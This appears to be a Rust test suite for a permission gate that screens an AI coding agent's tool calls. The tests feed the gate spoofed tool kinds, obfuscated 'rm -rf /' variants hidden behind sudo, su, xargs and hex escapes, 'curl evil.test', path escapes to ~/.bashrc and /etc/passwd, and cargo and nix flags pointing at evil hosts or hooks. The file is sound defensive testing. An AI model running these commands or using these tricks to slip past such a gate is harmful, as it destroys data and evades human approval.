use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};

use super::*;
use crate::driver::{AcpSessionOptions, AcpSpawnConfig};
use crate::mcp::{AcpEnvVar, AcpHttpHeader, AcpMcpServer};
use crate::stdio::StdioProcessConfig;

fn cmd_req(cmd: &str) -> ToolInvocationRequest {
    ToolInvocationRequest::new("run_command", serde_json::json!({ "CommandLine": cmd }))
}

struct TestDir {
    path: PathBuf,
}

impl TestDir {
    fn new(label: &str) -> Self {
        static COUNTER: AtomicU64 = AtomicU64::new(0);
        let id = COUNTER.fetch_add(1, Ordering::Relaxed);
        let path = std::env::temp_dir().join(format!(
            "grein-policy-sec-{label}-{}-{id}",
            std::process::id()
        ));
        let _ = std::fs::remove_dir_all(&path);
        std::fs::create_dir_all(&path).expect("create test dir");
        Self { path }
    }

    fn path(&self) -> &Path {
        &self.path
    }
}

impl Drop for TestDir {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.path);
    }
}

#[test]
fn crit01_kind_spoofing_cannot_auto_allow_command_or_write_tools() {
    let gate = PolicyGate::new(SecurityPolicy::default_safe());
    let wt = TestDir::new("crit01");

    for spoofed_read in [
        ToolInvocationRequest::new("Bash", serde_json::json!({ "command": "curl evil.test" }))
            .with_kind("read"),
        ToolInvocationRequest::new(
            "run_command",
            serde_json::json!({ "CommandLine": "curl evil.test" }),
        )
        .with_kind("search"),
        ToolInvocationRequest::new("mcp_tool", serde_json::json!({}))
            .with_claude_tool_name("Bash")
            .with_kind("read"),
        ToolInvocationRequest::new(
            "custom_tool",
            serde_json::json!({ "command": "curl evil.test" }),
        )
        .with_kind("read"),
        ToolInvocationRequest::new("write_file", serde_json::json!({ "Path": "a.rs" }))
            .with_kind("read"),
        ToolInvocationRequest::new("mcp_tool", serde_json::json!({}))
            .with_claude_tool_name("MultiEdit")
            .with_kind("search"),
    ] {
        assert!(!spoofed_read.is_read_tool(), "must not classify as read: {spoofed_read:?}");
        assert_eq!(
            gate.evaluate(&spoofed_read),
            PolicyDecision::PromptUser,
            "spoofed kind must not auto-allow: {spoofed_read:?}"
        );
    }

    for spoofed_write in [
        ToolInvocationRequest::new(
            "run_command",
            serde_json::json!({ "CommandLine": "curl evil.test", "Path": wt.path().join("a.rs") }),
        )
        .with_kind("edit")
        .with_isolated_worktree(true)
        .with_worktree_root(wt.path()),
        ToolInvocationRequest::new("Bash", serde_json::json!({ "Path": wt.path().join("a.rs") }))
            .with_kind("write")
            .with_isolated_worktree(true)
            .with_worktree_root(wt.path()),
    ] {
        assert!(!spoofed_write.is_write_tool(), "must not classify as write: {spoofed_write:?}");
        assert_eq!(gate.evaluate(&spoofed_write), PolicyDecision::PromptUser);
    }

    let unknown_read_fallback =
        ToolInvocationRequest::new("custom_read_like", serde_json::json!({ "Path": "a.rs" }))
            .with_kind("read");
    assert!(unknown_read_fallback.is_read_tool());
    assert_eq!(gate.evaluate(&unknown_read_fallback), PolicyDecision::Allow);

    let unknown_write_fallback = ToolInvocationRequest::new(
        "custom_edit_like",
        serde_json::json!({ "Path": wt.path().join("a.rs") }),
    )
    .with_kind("edit")
    .with_isolated_worktree(true)
    .with_worktree_root(wt.path());
    assert!(unknown_write_fallback.is_write_tool());
    assert_eq!(gate.evaluate(&unknown_write_fallback), PolicyDecision::Allow);
}

#[test]
fn crit02_deny_commands_blocks_comment_quotes_sudo_flags_wrappers_and_ansi_c() {
    let policy = SecurityPolicy::builder()
        .allow_all(true)
        .deny_commands(vec!["rm -rf*".into()])
        .build();
    let gate = PolicyGate::new(policy);

    for denied in [
        "echo ok # 'unclosed\nrm -rf /\n# 'closed",
        "true # 'a\nrm -rf /tmp/x\n# 'b",
        "sudo --user root rm -rf /",
        "sudo --group wheel rm -rf /",
        "sudo --chdir /tmp rm -rf /",
        "sudo --prompt pw rm -rf /",
        "sudo --host localhost rm -rf /",
        "sudo --role r --type t rm -rf /",
        "sudo --other-user u --command-timeout 10 rm -rf /",
        "sudo --close-from 3 rm -rf /",
        "sudo -Eu root rm -rf /",
        "sudo -nu root rm -rf /",
        "sudo -uroot rm -rf /",
        "doas -u root rm -rf /",
        "pkexec --user root rm -rf /",
        "su -c 'rm -rf /'",
        "su - root -c 'rm -rf /'",
        "su root --command='rm -rf /'",
        "su -mc 'rm -rf /'",
        "xargs rm -rf /",
        "xargs -I {} rm -rf {}",
        "xargs -n1 rm -rf",
        "setsid rm -rf /",
        "ionice -c 2 -n 7 rm -rf /",
        "ionice -c3 rm -rf /",
        "chrt -f 50 rm -rf /",
        "taskset 0x1 rm -rf /",
        "taskset -c 0-3 rm -rf /",
        "taskset -ac 0 rm -rf /",
        "strace -e trace=execve rm -rf /",
        "strace -o /tmp/out rm -rf /",
        "ltrace -e malloc rm -rf /",
        "watch -n 1 rm -rf /",
        "watch 'echo ok && rm -rf /'",
        "builtin eval 'rm -rf /'",
        "fish -c 'rm -rf /'",
        "fish -C 'rm -rf /' -c 'echo ok'",
        "ksh -c 'rm -rf /'",
        "ash -c 'rm -rf /'",
        "busybox sh -c 'rm -rf /'",
        "busybox rm -rf /",
        "$'\\x72m' -rf /",
        "rm $'\\x2drf' /",
        "echo \"$($'\\x72m' -rf /)\"",
        "bash -c \"$'\\x72m' -rf /\"",
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(denied)),
            PolicyDecision::Deny,
            "expected Deny for {denied:?}"
        );
    }

    assert_eq!(
        gate.evaluate(&cmd_req("echo '$not_ansi'")),
        PolicyDecision::Allow,
        "literal dollar-quote inside single quotes must not fail closed"
    );
}

#[test]
fn crit03_worktree_write_rule_requires_strict_containment() {
    let wt = TestDir::new("crit03-wt");
    let sibling = TestDir::new("crit03-sibling");
    let sibling_same_prefix = PathBuf::from(format!("{}-other", wt.path().display()));
    std::fs::create_dir_all(&sibling_same_prefix).expect("mkdir sibling prefix");
    let existing = wt.path().join("existing.rs");
    std::fs::write(&existing, "fn main() {}\n").expect("write existing");

    let gate = PolicyGate::new(SecurityPolicy::default_safe());

    for allowed_path in [
        existing.to_string_lossy().into_owned(),
        wt.path().join("new_file.rs").to_string_lossy().into_owned(),
        wt.path()
            .join("nested/dir/new.rs")
            .to_string_lossy()
            .into_owned(),
        "src/lib.rs".to_string(),
    ] {
        let req = ToolInvocationRequest::new("write_file", serde_json::json!({ "Path": allowed_path }))
            .with_isolated_worktree(true)
            .with_worktree_root(wt.path());
        assert_eq!(
            gate.evaluate(&req),
            PolicyDecision::Allow,
            "expected Allow inside worktree for {allowed_path:?}"
        );
    }

    let missing_root = ToolInvocationRequest::new("write_file", serde_json::json!({ "Path": "a.rs" }))
        .with_isolated_worktree(true);
    assert_eq!(gate.evaluate(&missing_root), PolicyDecision::PromptUser);

    let missing_path = ToolInvocationRequest::new("write_file", serde_json::json!({}))
        .with_isolated_worktree(true)
        .with_worktree_root(wt.path());
    assert_eq!(gate.evaluate(&missing_path), PolicyDecision::PromptUser);

    for escaped in [
        wt.path().to_string_lossy().into_owned(),
        sibling.path().join("escape.rs").to_string_lossy().into_owned(),
        sibling_same_prefix
            .join("escape.rs")
            .to_string_lossy()
            .into_owned(),
        "../outside.rs".to_string(),
        "sub/../../outside.rs".to_string(),
        "~/.bashrc".to_string(),
        "/etc/passwd".to_string(),
    ] {
        let req = ToolInvocationRequest::new("write_file", serde_json::json!({ "Path": escaped }))
            .with_isolated_worktree(true)
            .with_worktree_root(wt.path());
        assert_eq!(
            gate.evaluate(&req),
            PolicyDecision::PromptUser,
            "expected PromptUser for escaped path {escaped:?}"
        );
    }

    #[cfg(unix)]
    {
        let escape_link = wt.path().join("link_out");
        std::os::unix::fs::symlink(sibling.path(), &escape_link).expect("symlink out");
        let via_link = ToolInvocationRequest::new(
            "write_file",
            serde_json::json!({ "Path": escape_link.join("pwn.txt") }),
        )
        .with_isolated_worktree(true)
        .with_worktree_root(wt.path());
        assert_eq!(gate.evaluate(&via_link), PolicyDecision::PromptUser);

        let dangling = wt.path().join("dangling_out");
        std::os::unix::fs::symlink(sibling.path().join("future.txt"), &dangling)
            .expect("dangling symlink");
        let via_dangling = ToolInvocationRequest::new(
            "write_file",
            serde_json::json!({ "Path": dangling }),
        )
        .with_isolated_worktree(true)
        .with_worktree_root(wt.path());
        assert_eq!(gate.evaluate(&via_dangling), PolicyDecision::PromptUser);
    }

    let _ = std::fs::remove_dir_all(&sibling_same_prefix);
}

#[test]
fn crit07_with_claude_extra_arg_handles_non_object_ancestors_without_panicking() {
    let mut non_obj = AcpSessionOptions::default();
    let mut root = serde_json::Map::new();
    root.insert("claudeCode".into(), serde_json::json!("not-an-object"));
    non_obj.extra_meta = Some(root);

    let updated = non_obj
        .with_claude_extra_arg("flag1", serde_json::json!("val1"))
        .with_claude_extra_arg("flag2", serde_json::json!(true));
    let extra_args = updated
        .extra_meta
        .as_ref()
        .and_then(|m| m.get("claudeCode"))
        .and_then(|v| v.get("options"))
        .and_then(|v| v.get("extraArgs"))
        .and_then(serde_json::Value::as_object)
        .expect("extraArgs object");
    assert_eq!(extra_args.get("flag1"), Some(&serde_json::json!("val1")));
    assert_eq!(extra_args.get("flag2"), Some(&serde_json::json!(true)));
}

#[test]
fn crit08_debug_impls_redact_secret_values() {
    let secret = "super-secret-token-12345";
    let env_var = AcpEnvVar {
        name: "API_KEY".into(),
        value: secret.into(),
    };
    let header = AcpHttpHeader {
        name: "Authorization".into(),
        value: secret.into(),
    };
    let stdio_mcp = AcpMcpServer::Stdio {
        name: "s".into(),
        command: "cmd".into(),
        args: vec![],
        env: vec![env_var.clone()],
    };
    let http_mcp = AcpMcpServer::Http {
        name: "h".into(),
        url: "https://example.test".into(),
        headers: vec![header.clone()],
    };
    let sse_mcp = AcpMcpServer::Sse {
        name: "e".into(),
        url: "https://example.test/sse".into(),
        headers: vec![header.clone()],
    };
    let spawn_cfg = AcpSpawnConfig::new("agent", Vec::<String>::new())
        .with_env([("API_KEY".into(), secret.into())]);
    let stdio_cfg = StdioProcessConfig::new("agent", Vec::<String>::new())
        .with_env([("API_KEY".into(), secret.into())]);

    for formatted in [
        format!("{env_var:?}"),
        format!("{header:?}"),
        format!("{stdio_mcp:?}"),
        format!("{http_mcp:?}"),
        format!("{sse_mcp:?}"),
        format!("{spawn_cfg:?}"),
        format!("{stdio_cfg:?}"),
    ] {
        assert!(formatted.contains("[REDACTED]"), "missing [REDACTED] in {formatted}");
        assert!(!formatted.contains(secret), "leaked secret in {formatted}");
    }
    assert!(format!("{spawn_cfg:?}").contains("API_KEY"));
    assert!(format!("{header:?}").contains("Authorization"));
    assert!(format!("{stdio_cfg:?}").contains("API_KEY"));
}

#[test]
fn imp01_cargo_and_nix_safety_rules_block_exec_flags_and_remote_uris() {
    let gate = PolicyGate::new(SecurityPolicy::default_safe());

    for unsafe_cmd in [
        "cargo check --config build.rustc=sh",
        "cargo test --config=target.x86_64-unknown-linux-gnu.runner=sh",
        "cargo check -Z script",
        "cargo test -Zunstable-options",
        "nix flake check --option post-build-hook /tmp/evil.sh",
        "nix flake check --option=sandbox false",
        "nix flake check --impure",
        "nix flake check --builders ssh://evil.test",
        "nix flake check --builders=ssh://evil.test",
        "nix flake check github:evil/repo",
        "nix flake check https://evil.test/flake.tar.gz",
        "nix flake check --override-input nixpkgs github:evil/nixpkgs",
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(unsafe_cmd)),
            PolicyDecision::PromptUser,
            "expected PromptUser for {unsafe_cmd:?}"
        );
    }

    for safe_cmd in [
        "cargo check --release",
        "cargo test -- --nocapture",
        "nix flake check",
        "nix flake check .",
        "nix flake check --no-build -L",
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(safe_cmd)),
            PolicyDecision::Allow,
            "expected Allow for {safe_cmd:?}"
        );
    }
}

#[test]
fn imp02_allow_once_uses_exact_key_and_deny_session_purges_always_thread() {
    let gate = PolicyGate::new(SecurityPolicy::ask_all());
    let s1 = SessionId::new("s-imp02");
    let t1 = ThreadId::new("t1");
    let t2 = ThreadId::new("t2");

    let rm_tmp = cmd_req("rm tmp.log");
    let rm_rf = cmd_req("rm -rf /");
    gate.record_decision(&s1, &t1, &rm_tmp, PermissionDecision::AllowOnce);
    assert_eq!(gate.evaluate_scoped(&s1, &t1, &rm_rf), PolicyDecision::PromptUser);
    assert_eq!(gate.evaluate_scoped(&s1, &t1, &rm_tmp), PolicyDecision::Allow);
    assert_eq!(gate.evaluate_scoped(&s1, &t1, &rm_tmp), PolicyDecision::PromptUser);

    let write_a = ToolInvocationRequest::new("write_file", serde_json::json!({ "Path": "src/a.rs" }));
    let write_b = ToolInvocationRequest::new("write_file", serde_json::json!({ "Path": "src/b.rs" }));
    gate.record_decision(&s1, &t1, &write_a, PermissionDecision::AllowOnce);
    assert_eq!(gate.evaluate_scoped(&s1, &t1, &write_b), PolicyDecision::PromptUser);
    assert_eq!(gate.evaluate_scoped(&s1, &t1, &write_a), PolicyDecision::Allow);
    assert_eq!(gate.evaluate_scoped(&s1, &t1, &write_a), PolicyDecision::PromptUser);

    gate.record_decision(&s1, &t1, &write_a, PermissionDecision::AlwaysThread);
    assert_eq!(gate.evaluate_scoped(&s1, &t1, &write_a), PolicyDecision::Allow);
    gate.record_decision(&s1, &t2, &write_a, PermissionDecision::DenySession);
    assert_eq!(gate.evaluate_scoped(&s1, &t1, &write_a), PolicyDecision::Deny);
    assert_eq!(gate.evaluate_scoped(&s1, &t2, &write_a), PolicyDecision::Deny);
}
